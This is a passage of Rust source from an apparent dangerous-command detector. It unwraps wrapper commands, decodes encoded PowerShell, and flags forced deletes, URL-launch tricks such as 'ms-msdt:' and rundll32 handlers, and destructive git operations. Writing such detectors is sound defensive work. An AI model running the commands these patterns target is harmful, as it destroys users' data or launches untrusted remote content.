                "read-write",
                "seccomp",
                "shell",
                "tracelog",
                "version",
                "writable-etc",
                "writable-run-user",
                "writable-var",
                "writable-var-log",
                "x11",
            ],
            ..WrapperSpec::empty()
        }),
        "bwrap" => Some(WrapperSpec {
            long_valued: &[
                "add-seccomp",
                "args",
                "block-fd",
                "cap-add",
                "cap-drop",
                "chdir",
                "dev",
                "dir",
                "exec-label",
                "file-label",
                "gid",
                "hostname",
                "info-fd",
                "json-status-fd",
                "lock-file",
                "mqueue",
                "overlay-src",
                "perms",
                "pidns",
                "proc",
                "remount-ro",
                "ro-overlay",
                "seccomp",
                "size",
                "sync-fd",
                "tmp-overlay",
                "tmpfs",
                "uid",
                "unsetenv",
                "userns",
                "userns-block-fd",
                "userns2",
            ],
            long_valued_2: &[
                "bind",
                "bind-data",
                "bind-fd",
                "bind-try",
                "chmod",
                "dev-bind",
                "dev-bind-try",
                "file",
                "ro-bind",
                "ro-bind-data",
                "ro-bind-fd",
                "ro-bind-try",
                "setenv",
                "symlink",
            ],
            long_valued_3: &["overlay"],
            long_all: &[
                "add-seccomp",
                "args",
                "as-pid-1",
                "assert-userns-disabled",
                "bind",
                "bind-data",
                "bind-fd",
                "bind-try",
                "block-fd",
                "cap-add",
                "cap-drop",
                "chdir",
                "chmod",
                "clearenv",
                "dev",
                "dev-bind",
                "dev-bind-try",
                "die-with-parent",
                "dir",
                "disable-userns",
                "exec-label",
                "file",
                "file-label",
                "gid",
                "help",
                "hostname",
                "info-fd",
                "json-status-fd",
                "level-prefix",
                "lock-file",
                "mqueue",
                "new-session",
                "overlay",
                "overlay-src",
                "perms",
                "pidns",
                "proc",
                "remount-ro",
                "ro-bind",
                "ro-bind-data",
                "ro-bind-fd",
                "ro-bind-try",
                "ro-overlay",
                "seccomp",
                "setenv",
                "share-net",
                "size",
                "symlink",
                "sync-fd",
                "tmp-overlay",
                "tmpfs",
                "uid",
                "unshare-all",
                "unshare-cgroup",
                "unshare-cgroup-try",
                "unshare-ipc",
                "unshare-net",
                "unshare-pid",
                "unshare-user",
                "unshare-user-try",
                "unshare-uts",
                "unsetenv",
                "userns",
                "userns-block-fd",
                "userns2",
                "version",
            ],
            ..WrapperSpec::empty()
        }),
        "numactl" => Some(WrapperSpec {
            short_valued: &['C', 'N', 'i', 'm', 'p'],
            long_valued: &[
                "cpunodebind",
                "file",
                "interleave",
                "length",
                "membind",
                "offset",
                "physcpubind",
                "preferred",
                "shm",
            ],
            long_all: &[
                "all",
                "balancing",
                "cpunodebind",
                "dump",
                "dump-nodes",
                "file",
                "hardware",
                "help",
                "huge",
                "interleave",
                "length",
                "localalloc",
                "membind",
                "offset",
                "physcpubind",
                "preferred",
                "shm",
                "show",
                "strict",
                "touch",
                "verify",
                "version",
            ],
            abort_on_short: &['H', 's'],
            abort_on_long: &["hardware", "show"],
            ..WrapperSpec::empty()
        }),
        "fakeroot" => Some(WrapperSpec {
            short_valued: &['l', 'f', 'i', 's', 'b'],
            long_valued: &["faked", "fd-base", "lib"],
            long_all: &["faked", "fd-base", "help", "lib", "unknown-is-real", "version"],
            ..WrapperSpec::empty()
        }),
        "dbus-run-session" => Some(WrapperSpec {
            long_valued: &["config-file", "dbus-daemon"],
            long_all: &["config-file", "dbus-daemon", "help", "version"],
            ..WrapperSpec::empty()
        }),
        "xvfb-run" => Some(WrapperSpec {
            short_valued: &['e', 'f', 'n', 'p', 's', 'w'],
            long_valued: &["auth-file", "error-file", "server-args", "server-num", "wait", "xauth-protocol"],
            long_all: &[
                "auth-file",
                "auto-display",
                "auto-servernum",
                "error-file",
                "help",
                "listen-tcp",
                "server-args",
                "server-num",
                "wait",
                "xauth-protocol",
            ],
            ..WrapperSpec::empty()
        }),
        "caffeinate" => Some(WrapperSpec { short_valued: &['t', 'w'], ..WrapperSpec::empty() }),
        "cpulimit" => Some(WrapperSpec {
            short_valued: &['l', 'p', 'e', 'P', 'c'],
            long_valued: &["cpu", "exe", "limit", "path", "pid"],
            long_all: &[
                "background",
                "cpu",
                "exe",
                "help",
                "include-children",
                "lazy",
                "limit",
                "monitor-forks",
                "path",
                "pid",
                "quiet",
                "verbose",
            ],
            abort_on_short: &['p', 'e', 'P'],
            abort_on_long: &["exe", "path", "pid"],
            ..WrapperSpec::empty()
        }),
        "faketime" => Some(WrapperSpec {
            long_all: &["exclude-monotonic", "follow-clock", "help", "multithreading", "verbose", "version"],
            positional_skip: 1,
            ..WrapperSpec::empty()
        }),
        "proxychains" | "proxychains4" => Some(WrapperSpec { short_valued: &['f'], ..WrapperSpec::empty() }),
        "torsocks" => Some(WrapperSpec {
            short_valued: &['u', 'p', 'a', 'P', 'c'],
            long_valued: &["address", "config", "pass", "port", "user"],
            long_all: &["address", "config", "debug", "help", "isolate", "pass", "port", "shell", "user", "version"],
            ..WrapperSpec::empty()
        }),
        "valgrind" => Some(WrapperSpec {
            long_all: &[
                "error-exitcode",
                "fair-sched",
                "help",
                "help-debug",
                "help-dyn-options",
                "leak-check",
                "quiet",
                "show-leak-kinds",
                "time-stamp",
                "trace-children",
                "track-fds",
                "track-origins",
                "undef-value-errors",
                "verbose",
                "version",
            ],
            ..WrapperSpec::empty()
        }),
        "cgexec" => Some(WrapperSpec {
            short_valued: &['g'],
            long_all: &["cancel-sticky", "help", "sticky"],
            ..WrapperSpec::empty()
        }),
        _ => None,
    }
}

enum IpFlag {
    Valued,
    Bool { is_all: bool },
}

fn ip_flag_kind(flag: &str) -> Option<IpFlag> {
    if flag.is_empty() {
        return None;
    }
    if matches!(flag, "4" | "6" | "M" | "B" | "0") {
        return Some(IpFlag::Bool { is_all: false });
    }
    if "all".starts_with(flag) {
        return Some(IpFlag::Bool { is_all: true });
    }
    if "netns".starts_with(flag) {
        return Some(IpFlag::Valued);
    }
    if "family".starts_with(flag) || "batch".starts_with(flag) || "loops".starts_with(flag) {
        return Some(IpFlag::Valued);
    }
    if flag.len() >= 2 && "rcvbuf".starts_with(flag) {
        return Some(IpFlag::Valued);
    }
    if "force".starts_with(flag)
        || "brief".starts_with(flag)
        || "resolve".starts_with(flag)
        || (flag.len() >= 2 && "tshort".starts_with(flag))
        || "timestamp".starts_with(flag)
        || "Version".starts_with(flag)
        || "statistics".starts_with(flag)
        || "stats".starts_with(flag)
        || "details".starts_with(flag)
        || "human-readable".starts_with(flag)
        || "iec".starts_with(flag)
        || "json".starts_with(flag)
        || "pretty".starts_with(flag)
        || "oneline".starts_with(flag)
        || "Numeric".starts_with(flag)
        || "color".starts_with(flag)
    {
        return Some(IpFlag::Bool { is_all: false });
    }
    None
}

fn is_ip_netns_obj(s: &str) -> bool {
    matches!(s, "ne" | "net" | "netn" | "netns")
}

fn is_ip_exec_cmd(s: &str) -> bool {
    matches!(s, "e" | "ex" | "exe" | "exec")
}

/// Skip optional `ip` flags and unwrap `ip [flags] netns exec [NAME] <cmd...>`.
fn analyze_ip_netns_exec(rest: &[String]) -> Result<Option<usize>, &'static str> {
    let mut i = 0;
    let mut all_ns = false;
    while let Some(a) = rest.get(i) {
        if a == "--" {
            i += 1;
            break;
        }
        let Some(raw) = a.strip_prefix("--").or_else(|| a.strip_prefix('-')) else {
            break;
        };
        if raw.is_empty() {
            break;
        }
        let (flag, inline) = match raw.split_once('=') {
            Some((f, v)) => (f, Some(v)),
            None => (raw, None),
        };
        match ip_flag_kind(flag) {
            Some(IpFlag::Valued) => {
                i += if inline.is_some() { 1 } else { 2 };
            }
            Some(IpFlag::Bool { is_all }) => {
                if is_all {
                    all_ns = true;
                }
                i += 1;
            }
            None => return Err("unrecognized wrapper option"),
        }
    }
    if rest.get(i).is_some_and(|w| is_ip_netns_obj(w)) && rest.get(i + 1).is_some_and(|w| is_ip_exec_cmd(w)) {
        let cmd_idx = if all_ns { i + 2 } else { i + 3 };
        if rest.get(cmd_idx).is_some() {
            return Ok(Some(cmd_idx));
        }
    }
    Ok(None)
}

fn is_ast_grep_flag(tok: &str) -> bool {
    if let Some(long) = tok.strip_prefix("--") {
        let name = long.split_once('=').map_or(long, |(f, _)| f);
        return matches!(
            name,
            "pattern"
                | "selector"
                | "strictness"
                | "kind"
                | "rewrite"
                | "lang"
                | "debug-query"
                | "config"
                | "follow"
                | "custom-languages"
                | "no-ignore"
                | "stdin"
                | "globs"
                | "json"
                | "heading"
                | "color"
                | "format"
                | "report-style"
                | "rule"
                | "inline-rules"
                | "filter"
                | "interactive"
                | "update-all"
                | "context"
                | "before"
                | "after"
                | "threads"
                | "files"
                | "skip-snapshot-tests"
                | "snapshot-dir"
                | "include-metadata"
                | "inspect"
                | "help"
                | "version"
        );
    }
    if let Some(short) = tok.strip_prefix('-')
        && let Some(first) = short.chars().next()
    {
        return matches!(first, 'p' | 'l' | 'r' | 'k' | 'i' | 'U' | 'A' | 'B' | 'C' | 'h' | 'V');
    }
    false
}

/// Detect `ast-grep` (`sg`) CLI invocations so they are not unwrapped as shadow-utils `sg`.
pub(crate) fn is_ast_grep_invocation(rest: &[String]) -> bool {
    let Some(first) = rest.first().map(|s| script_operand(s)) else {
        return false;
    };
    if matches!(first, "run" | "scan" | "test" | "new" | "lsp" | "outline" | "completions" | "help") {
        return true;
    }
    if is_ast_grep_flag(first) {
        return true;
    }
    // `sg <path> --pattern ...` / `sg <path> -p ...` (single positional path before ast-grep flag, never `-c`).
    if !first.starts_with('-')
        && let Some(second) = rest.get(1).map(|s| script_operand(s))
        && is_ast_grep_flag(second)
    {
        return true;
    }
    false
}

/// Parse shadow-utils `sg [-] [group [[-c] command]]`, returning `Ok(None)` for `ast-grep` or
/// interactive subshell forms without a command operand.
fn analyze_sg(rest: &[String]) -> Result<Option<String>, &'static str> {
    if is_ast_grep_invocation(rest) {
        return Ok(None);
    }
    let mut i = 0;
    let mut skipped_group = false;
    while let Some(raw) = rest.get(i) {
        let a = script_operand(raw);
        if a == "-" && !skipped_group {
            i += 1;
            continue;
        }
        if a == "-c" {
            return Ok(rest.get(i + 1).map(|s| script_operand(s).to_string()));
        }
        if let Some(inline) = a.strip_prefix("-c")
            && !inline.is_empty()
        {
            return Ok(Some(inline.to_string()));
        }
        if a.starts_with("--") {
            return Err("unrecognized wrapper option");
        }
        if a.starts_with('-') && a.len() > 1 {
            i += 1;
            continue;
        }
        if !skipped_group {
            skipped_group = true;
            i += 1;
            continue;
        }
        let joined = rest[i..].iter().map(|s| script_operand(s)).collect::<Vec<_>>().join(" ");
        return Ok(Some(joined));
    }
    Ok(None)
}

fn analyze_wrapper<'a>(wrapper: &str, rest: &'a [String]) -> WrappedTarget<'a> {
    match wrapper {
        "command" => {
            if is_command_query(rest) {
                return WrappedTarget::None;
            }
            let r = scan_wrapper_args(rest, &WrapperSpec::empty());
            WrappedTarget::Exec(&rest[r.next_index..])
        }
        "builtin" => {
            let tail = if rest.first().is_some_and(|a| a == "--") { &rest[1..] } else { rest };
            if tail.is_empty() { WrappedTarget::None } else { WrappedTarget::Exec(tail) }
        }
        "coproc" => {
            let tail = if rest.first().is_some_and(|a| a == "{") {
                &rest[1..]
            } else if rest.get(1).is_some_and(|a| a == "{") {
                &rest[2..]
            } else {
                rest
            };
            if tail.is_empty() { WrappedTarget::None } else { WrappedTarget::Exec(tail) }
        }
        "env" => {
            let spec = env_wrapper_spec();
            if let Some((payload, tail_idx)) = env_split_string_parts(rest) {
                let mut combined = Vec::new();
                if let Some(p) = payload {
                    combined.extend(split_env_split_string(&p));
                }
                combined.extend(rest[tail_idx..].iter().cloned());
                if combined.is_empty() {
                    return WrappedTarget::None;
                }
                if env_split_string_parts(&combined).is_some() {
                    let env_argv: Vec<String> = std::iter::once("env".to_string()).chain(combined).collect();
                    return WrappedTarget::ExecOwned(env_argv);
                }
                let r = scan_wrapper_args(&combined, &spec);
                let tail = &combined[r.next_index..];
                return if tail.is_empty() { WrappedTarget::None } else { WrappedTarget::ExecOwned(tail.to_vec()) };
            }
            let r = scan_wrapper_args(rest, &spec);
            WrappedTarget::Exec(&rest[r.next_index..])
        }
        "timeout" => {
            let spec = wrapper_spec("timeout").unwrap();
            let r = scan_wrapper_args(rest, &spec);
            let mut idx = r.next_index;
            if let Some(a) = rest.get(idx)
                && a.trim_end_matches(['s', 'm', 'h', 'd']).parse::<f64>().is_ok()
            {
                idx += 1;
            }
            WrappedTarget::Exec(&rest[idx.min(rest.len())..])
        }
        "flock" | "runuser" => {
            let scan = scan_shell_option(rest, &shell_option_spec(wrapper).unwrap());
            if let Some(script) = scan.script {
                return WrappedTarget::ShellScript(script);
            }
            let spec = wrapper_spec(wrapper).unwrap();
            let r = scan_wrapper_args(rest, &spec);
            WrappedTarget::Exec(&rest[r.next_index..])
        }
        "watch" => {
            let spec = wrapper_spec("watch").unwrap();
            let r = scan_wrapper_args(rest, &spec);
            let tail = &rest[r.next_index..];
            if tail.is_empty() {
                WrappedTarget::None
            } else if r.recorded_flag {
                WrappedTarget::Exec(tail)
            } else {
                WrappedTarget::ShellScript(tail.iter().map(|a| script_operand(a)).collect::<Vec<_>>().join(" "))
            }
        }
        "script" | "su" => match scan_shell_option(rest, &shell_option_spec(wrapper).unwrap()).script {
            Some(script) => WrappedTarget::ShellScript(script),
            None => WrappedTarget::None,
        },
        "sg" => match analyze_sg(rest) {
            Ok(Some(script)) => WrappedTarget::ShellScript(script),
            Ok(None) | Err(_) => WrappedTarget::None,
        },
        "ip" => match analyze_ip_netns_exec(rest) {
            Ok(Some(idx)) => WrappedTarget::Exec(&rest[idx..]),
            Ok(None) | Err(_) => WrappedTarget::None,
        },
        "parallel" => {
            let spec = wrapper_spec("parallel").unwrap();
            let r = scan_wrapper_args(rest, &spec);
            let rem = &rest[r.next_index..];
            if let Some(sep) = rem.iter().position(|a| matches!(a.as_str(), ":::" | "::::")) {
                WrappedTarget::Parallel { before: &rem[..sep], after: &rem[sep + 1..] }
            } else {
                WrappedTarget::Parallel { before: rem, after: &[] }
            }
        }
        other => {
            let Some(spec) = wrapper_spec(other) else {
                return WrappedTarget::None;
            };
            let r = scan_wrapper_args(rest, &spec);
            if r.aborted { WrappedTarget::None } else { WrappedTarget::Exec(&rest[r.next_index..]) }
        }
    }
}

enum WrapperStep {
    Owned(Vec<String>),
    Advance(usize),
    Done,
}

fn check_wrapper_step(cur: &[String]) -> Result<WrapperStep, &'static str> {
    let Some(first) = cur.first() else {
        return Ok(WrapperStep::Done);
    };
    let cmd = base(first);
    let args = &cur[1..];
    if cmd == "parallel"
        && args.iter().any(|a| matches!(a.as_str(), ":::" | "::::") || contains_parallel_placeholder(a))
    {
        return Err("`parallel` builds commands at run time");
    }
    if !is_wrapper(&cmd) || args.is_empty() {
        return Ok(WrapperStep::Done);
    }
    if cmd == "ip" {
        return match analyze_ip_netns_exec(args) {
            Ok(Some(idx)) => Ok(WrapperStep::Advance(1 + idx)),
            Ok(None) => Ok(WrapperStep::Done),
            Err(reason) => Err(reason),
        };
    }
    if cmd == "sg" {
        return analyze_sg(args).map(|_| WrapperStep::Done);
    }
    if let Some(sh_spec) = shell_option_spec(&cmd) {
        let scan = scan_shell_option(args, &sh_spec);
        if scan.unrecognized_long {
            return Err("unrecognized wrapper option");
        }
        if !matches!(cmd.as_str(), "flock" | "runuser") || scan.script.is_some() {
            return Ok(WrapperStep::Done);
        }
    } else if let Some(spec) = wrapper_spec(&cmd)
        && scan_wrapper_args(args, &spec).unrecognized_long
    {
        return Err("unrecognized wrapper option");
    }
    Ok(match analyze_wrapper(&cmd, args) {
        WrappedTarget::Exec(slice) => WrapperStep::Advance(cur.len() - slice.len()),
        WrappedTarget::ExecOwned(vec) => WrapperStep::Owned(vec),
        WrappedTarget::ShellScript(_) | WrappedTarget::Parallel { .. } | WrappedTarget::None => WrapperStep::Done,
    })
}

/// Detect wrapper constructs whose target commands are rewritten dynamically at run time (such as
/// GNU `parallel` with `:::`/`::::` or replacement placeholders) or whose unrecognized `--option`
/// could consume a separate value token, so `shellparse` marks them not analyzable.
pub(crate) fn wrapper_parse_problem(argv: &[String]) -> Option<&'static str> {
    let mut owned: Option<Vec<String>> = None;
    let mut rest = argv;
    for _ in 0..MAX_DEPTH {
        let step = match check_wrapper_step(owned.as_deref().unwrap_or(rest)) {
            Ok(s) => s,
            Err(reason) => return Some(reason),
        };
        match step {
            WrapperStep::Done => return None,
            WrapperStep::Owned(vec) => owned = Some(vec),
            WrapperStep::Advance(offset) => {
                if let Some(buf) = owned.as_mut() {
                    buf.drain(..offset);
                } else {
                    rest = &rest[offset..];
                }
            }
        }
    }
    None
}

/// Split GNU `env -S` / `--split-string` payload into arguments following coreutils rules
/// (whitespace and unquoted `\_` separate arguments; double quotes turn `\_` into spaces;
/// single quotes are literal; `\c` stops processing; unquoted `#` at word start begins a comment;
/// unquoted/double-quoted `$` marks dynamic expansion).
fn split_env_split_string(payload: &str) -> Vec<String> {
    let mut args = Vec::new();
    let mut cur = String::new();
    let mut in_word = false;
    let mut has_dyn = false;
    let mut chars = payload.chars().peekable();
    let flush = |args: &mut Vec<String>, cur: &mut String, in_word: &mut bool, has_dyn: &mut bool| {
        if *in_word {
            let text = std::mem::take(cur);
            if *has_dyn {
                if text.is_empty() || text == OPAQUE_EXPANSION {
                    args.push(DYN.to_string());
                } else {
                    args.push(format!("{DYN_SCRIPT_PREFIX}{text}"));
                }
            } else {
                args.push(text);
            }
            *in_word = false;
            *has_dyn = false;
        }
    };
    while let Some(c) = chars.next() {
        match c {
            ' ' | '\t' | '\n' | '\r' => {
                flush(&mut args, &mut cur, &mut in_word, &mut has_dyn);
            }
            '#' if !in_word => {
                for ch in chars.by_ref() {
                    if ch == '\n' {
                        break;
                    }
                }
            }
            '\'' => {
                in_word = true;
                for ch in chars.by_ref() {
                    if ch == '\'' {
                        break;
                    }
                    cur.push(ch);
                }
            }
            '"' => {
                in_word = true;
                while let Some(ch) = chars.next() {
                    if ch == '"' {
                        break;
                    }
                    if ch == '\\' {
                        match chars.next() {
                            Some('_') => cur.push(' '),
                            Some('t') => cur.push('\t'),
                            Some('n') => cur.push('\n'),
                            Some('r') => cur.push('\r'),
                            Some('f') => cur.push('\x0c'),
                            Some('v') => cur.push('\x0b'),
                            Some('c') => {
                                flush(&mut args, &mut cur, &mut in_word, &mut has_dyn);
                                return args;
                            }
                            Some(other @ ('\\' | '"' | '\'' | '$' | '#')) => cur.push(other),
                            Some(other) => {
                                cur.push('\\');
                                cur.push(other);
                            }
                            None => cur.push('\\'),
                        }
                    } else if ch == '$' {
                        has_dyn = true;
                        cur.push('$');
                    } else {
                        cur.push(ch);
                    }
                }
            }
            '\\' => match chars.next() {
                Some('_') => {
                    flush(&mut args, &mut cur, &mut in_word, &mut has_dyn);
                }
                Some('t') => {
                    in_word = true;
                    cur.push('\t');
                }
                Some('n') => {
                    in_word = true;
                    cur.push('\n');
                }
                Some('r') => {
                    in_word = true;
                    cur.push('\r');
                }
                Some('f') => {
                    in_word = true;
                    cur.push('\x0c');
                }
                Some('v') => {
                    in_word = true;
                    cur.push('\x0b');
                }
                Some('c') => {
                    flush(&mut args, &mut cur, &mut in_word, &mut has_dyn);
                    return args;
                }
                Some(other @ ('#' | '$' | '\\' | '"' | '\'')) => {
                    in_word = true;
                    cur.push(other);
                }
                Some(other) => {
                    in_word = true;
                    cur.push(other);
                }
                None => {
                    in_word = true;
                    cur.push('\\');
                }
            },
            '$' => {
                in_word = true;
                has_dyn = true;
                cur.push('$');
            }
            other => {
                in_word = true;
                cur.push(other);
            }
        }
    }
    flush(&mut args, &mut cur, &mut in_word, &mut has_dyn);
    args
}

fn env_wrapper_spec() -> WrapperSpec<'static> {
    WrapperSpec {
        short_valued: &['u', 'C', 'P', 'a'],
        long_valued: &["unset", "chdir", "argv0"],
        long_all: &[
            "ignore-environment",
            "null",
            "unset",
            "chdir",
            "split-string",
            "block-signal",
            "default-signal",
            "ignore-signal",
            "list-signal-handling",
            "debug",
            "help",
            "version",
            "argv0",
        ],
        env_assignments: true,
        allow_bare_dash: true,
        ..WrapperSpec::empty()
    }
}

/// Inspect leading `env` options for `-S` / `--split-string` (including GNU long-option prefix
/// abbreviations such as `--s` / `--split` and bundled short flags such as `-iS` or `-vS...`,
/// while ignoring non-`-S` value-taking flags like `-uS` or `--unset` and stopping at `--` or the
/// first operand/`NAME=VAL`). Returns `Some((payload_opt, tail_start_idx))` when `-S` appears
/// (`tail_start_idx` indexes trailing `env` args after the `-S` payload), or `None` when no
/// split-string option precedes the wrapped command.
fn env_split_string_parts(rest: &[String]) -> Option<(Option<String>, usize)> {
    let mut i = 0;
    while i < rest.len() {
        let raw = script_operand(&rest[i]);
        if raw == "--" {
            return None;
        }
        if raw.starts_with("--") {
            let (flag, inline) = match raw.split_once('=') {
                Some((f, v)) => (f, Some(v)),
                None => (raw, None),
            };
            if env_long_flag_matches(flag, "--split-string") {
                return if let Some(v) = inline {
                    Some(((!v.is_empty()).then(|| v.to_string()), i + 1))
                } else {
                    let payload = rest.get(i + 1).map(|s| script_operand(s).to_string()).filter(|s| !s.is_empty());
                    Some((payload, (i + 2).min(rest.len())))
                };
            }
            if inline.is_none() && env_long_flag_takes_value(flag) {
                i += 2;
                continue;
            }
            i += 1;
            continue;
        }
        if raw.starts_with('-') && raw.len() > 1 {
            if matches!(raw, "-u" | "-C" | "-P" | "-a") {
                i += 2;
                continue;
            }
            let short = &raw[1..];
            for (byte_idx, ch) in short.char_indices() {
                if matches!(ch, 'u' | 'C' | 'P' | 'a') {
                    if byte_idx + ch.len_utf8() == short.len() {
                        i += 1;
                    }
                    break;
                }
                if ch == 'S' {
                    let after = byte_idx + 1;
                    if after < short.len() {
                        return Some((Some(short[after..].to_string()), i + 1));
                    }
                    let payload = rest.get(i + 1).map(|s| script_operand(s).to_string()).filter(|s| !s.is_empty());
                    return Some((payload, (i + 2).min(rest.len())));
                }
            }
            i += 1;
            continue;
        }
        return None;
    }
    None
}

/// Inspect leading `env` options for `-S` / `--split-string`, returning `Some(Some(payload))`,
/// `Some(None)` when `-S` has an empty/missing payload, or `None` when absent.
pub(crate) fn env_split_string(rest: &[String]) -> Option<Option<String>> {
    env_split_string_parts(rest).map(|(payload, _)| payload)
}

/// Normalize PowerShell parameter prefixes (ASCII `-` / `/`, plus Unicode en-dash `–`,
/// em-dash `—`, and horizontal bar `―`) to `-`.
pub(crate) fn normalize_ps_prefix(arg: &str) -> String {
    let mut chars = arg.chars();
    let Some(first) = chars.next() else {
        return String::new();
    };
    if matches!(first, '-' | '/' | '\u{2013}' | '\u{2014}' | '\u{2015}') {
        let mut out = String::with_capacity(arg.len());
        out.push('-');
        out.push_str(chars.as_str());
        out
    } else {
        arg.to_string()
    }
}

fn ps_flag_prefix(arg: &str, min_prefix: &str, full: &str) -> bool {
    let norm = normalize_ps_prefix(arg).to_ascii_lowercase();
    let name = norm.split(':').next().unwrap_or(&norm);
    name.starts_with(min_prefix) && full.starts_with(name)
}

fn ps_encoded_command(rest: &[String]) -> Option<String> {
    for (i, a) in rest.iter().enumerate() {
        let norm = normalize_ps_prefix(a).to_ascii_lowercase();
        let flag = norm.split(':').next().unwrap_or(&norm);
        if (flag == "-e" || flag == "-ec" || (flag.starts_with("-en") && "-encodedcommand".starts_with(flag)))
            && !ps_flag_prefix(a, "-ex", "-executionpolicy")
        {
            if let Some((_, inline)) = a.split_once(':') {
                return Some(inline.to_string());
            }
            return rest.get(i + 1).cloned();
        }
    }
    None
}

fn decode_ps_encoded_command(b64: &str) -> Option<String> {
    use base64::Engine as _;
    let bytes = base64::engine::general_purpose::STANDARD.decode(b64.trim()).ok()?;
    if bytes.is_empty() || !bytes.len().is_multiple_of(2) {
        return None;
    }
    let u16s: Vec<u16> = bytes.as_chunks::<2>().0.iter().copied().map(u16::from_le_bytes).collect();
    String::from_utf16(&u16s).ok()
}

fn tokenize_ps(script: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut in_word = false;
    let mut chars = script.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '`' => {
                in_word = true;
                if let Some(n) = chars.next()
                    && n != '\n'
                    && n != '\r'
                {
                    cur.push(n);
                }
            }
            '\'' => {
                in_word = true;
                while let Some(ch) = chars.next() {
                    if ch == '\'' {
                        if chars.peek() == Some(&'\'') {
                            chars.next();
                            cur.push('\'');
                        } else {
                            break;
                        }
                    } else {
                        cur.push(ch);
                    }
                }
            }
            '"' => {
                in_word = true;
                while let Some(ch) = chars.next() {
                    if ch == '`' {
                        if let Some(n) = chars.next() {
                            cur.push(n);
                        }
                    } else if ch == '"' {
                        break;
                    } else {
                        cur.push(ch);
                    }
                }
            }
            ';' | '|' | '&' | '\n' | '\r' => {
                if in_word {
                    out.push(std::mem::take(&mut cur));
                    in_word = false;
                }
                out.push(c.to_string());
            }
            c if c.is_whitespace() => {
                if in_word {
                    out.push(std::mem::take(&mut cur));
                    in_word = false;
                }
            }
            other => {
                in_word = true;
                cur.push(other);
            }
        }
    }
    if in_word {
        out.push(cur);
    }
    out
}

fn ps_dangerous(script: &str, depth: usize, opts: Options<'_>) -> MatchSet {
    let mut found = MatchSet::EMPTY;
    if depth > MAX_DEPTH {
        found.insert(Match::WindowsForceDelete);
        return found;
    }
    let words = tokenize_ps(script);
    if force_delete_cmdlet(&words) {
        found.insert(Match::WindowsForceDelete);
    }
    for seg in words.split(|w| matches!(w.as_str(), ";" | "|" | "&" | "\n" | "\r")) {
        if seg.is_empty() {
            continue;
        }
        let c = base(&seg[0]);
        let r = &seg[1..];
        if matches!(c.as_str(), "pwsh" | "powershell") {
            found.union(ps_invocation(r, depth, opts, true));
        } else if matches!(c.as_str(), "bash" | "sh" | "zsh" | "dash" | "ksh" | "ash") {
            found.union(exec_match_inner(seg, depth + 1, opts, true));
        }
        if (c == "cmd" && cmd_force_delete(r))
            || (matches!(c.as_str(), "del" | "erase") && r.iter().any(|a| a.eq_ignore_ascii_case("/f")))
            || (matches!(c.as_str(), "rd" | "rmdir")
                && r.iter().any(|a| a.eq_ignore_ascii_case("/s"))
                && r.iter().any(|a| a.eq_ignore_ascii_case("/q")))
            || (opts.windows && c == "rm" && rm_forced(r))
        {
            found.insert(Match::WindowsForceDelete);
        }
        if shell_execute_url(seg) {
            found.insert(Match::WindowsShellExecute);
        }
        if !opts.disabled.contains(Match::DestructiveGit) && c == "git" && git_destructive(r, opts.cwd) {
            found.insert(Match::DestructiveGit);
        }
    }
    found
}

fn contains_url_scheme(s: &str) -> bool {
    let lower = s.to_ascii_lowercase();
    lower.contains("http://")
        || lower.contains("https://")
        || lower.contains("file://")
        || lower.contains("ftp://")
        || lower.contains("ms-msdt:")
}

fn shell_execute_url(seg: &[String]) -> bool {
    if seg.is_empty() {
        return false;
    }
    let cmd = base(&seg[0]);
    let rest = &seg[1..];
    if matches!(cmd.as_str(), "start-process" | "saps" | "start" | "invoke-item" | "ii" | "explorer") {
        return rest.iter().any(|a| contains_url_scheme(a));
    }
    if cmd == "cmd" {
        let joined = rest.join(" ");
        let lower = joined.to_ascii_lowercase();
        if lower.contains("start ") && contains_url_scheme(&lower) {
            return true;
        }
    }
    if cmd == "rundll32" {
        let joined = rest.join(" ").to_ascii_lowercase();
        if joined.contains("fileprotocolhandler") && contains_url_scheme(&joined) {
            return true;
        }
    }
    false
}

const RM_LONG_OPTIONS: &[&str] = &[
    "force",
    "interactive",
    "one-file-system",
    "no-preserve-root",
    "preserve-root",
    "recursive",
    "dir",
    "verbose",
    "help",
    "version",
];

/// `-f` / `--force` (including unambiguous GNU prefix abbreviations `--f`, `--fo`, `--for`,
/// `--forc`) before `--`, or any operand that is an unexpanded variable / substitution.
fn rm_forced(args: &[String]) -> bool {
    args.iter().any(|a| is_dyn(a))
        || args.iter().take_while(|a| a.as_str() != "--").any(|a| {
            if let Some(long) = a.strip_prefix("--") {
                let spelled = long.split('=').next().unwrap_or("");
                gnu_long_option(RM_LONG_OPTIONS, spelled) == Some("force")
            } else {
                a.strip_prefix('-').is_some_and(|f| f.contains('f'))
            }
        })
}

#[derive(Clone, Copy, Debug)]
enum GitArg<'a> {
    Long(&'a str, Option<&'a str>),
    Negated(&'a str),
    Short(char),
    Operand(&'a str),
    Pathspec(&'a str),
}

struct GitInvocation<'a> {
    sub: &'a str,
    args: &'a [String],
    dirs: Vec<&'a str>,
    unknown_dir: bool,
    git_dir: Option<&'a str>,
}

const RESET_LONG_OPTIONS: &[&str] = &[
    "auto-advance",
    "hard",
    "intent-to-add",
    "inter-hunk-context",
    "keep",
    "merge",
    "mixed",
    "patch",
    "pathspec-file-nul",
    "pathspec-from-file",
    "quiet",
    "recurse-submodules",
    "refresh",
    "soft",
    "unified",
];

const CLEAN_LONG_OPTIONS: &[&str] = &["dry-run", "exclude", "force", "interactive", "quiet"];

const CHECKOUT_LONG_OPTIONS: &[&str] = &[
    "auto-advance",
    "conflict",
    "detach",
    "force",
    "guess",
    "ignore-other-worktrees",
    "ignore-skip-worktree-bits",
    "inter-hunk-context",
    "merge",
    "orphan",
    "ours",
    "overlay",
    "overwrite-ignore",
    "patch",
    "pathspec-file-nul",
    "pathspec-from-file",
    "progress",
    "quiet",
    "recurse-submodules",
    "theirs",
    "track",
    "unified",
];

const RESTORE_LONG_OPTIONS: &[&str] = &[
    "conflict",
    "ignore-skip-worktree-bits",
    "ignore-unmerged",
    "inter-hunk-context",
    "merge",
    "ours",
    "overlay",
    "patch",
    "pathspec-file-nul",
    "pathspec-from-file",
    "progress",
    "quiet",
    "recurse-submodules",
    "source",
    "staged",
    "theirs",
    "unified",
    "worktree",
];

const PUSH_LONG_OPTIONS: &[&str] = &[
    "all",
    "atomic",
    "branches",
    "delete",
    "dry-run",
    "exec",
    "follow-tags",
    "force",
    "force-if-includes",
    "force-with-lease",
    "ipv4",
    "ipv6",
    "mirror",
    "porcelain",
    "progress",
    "prune",
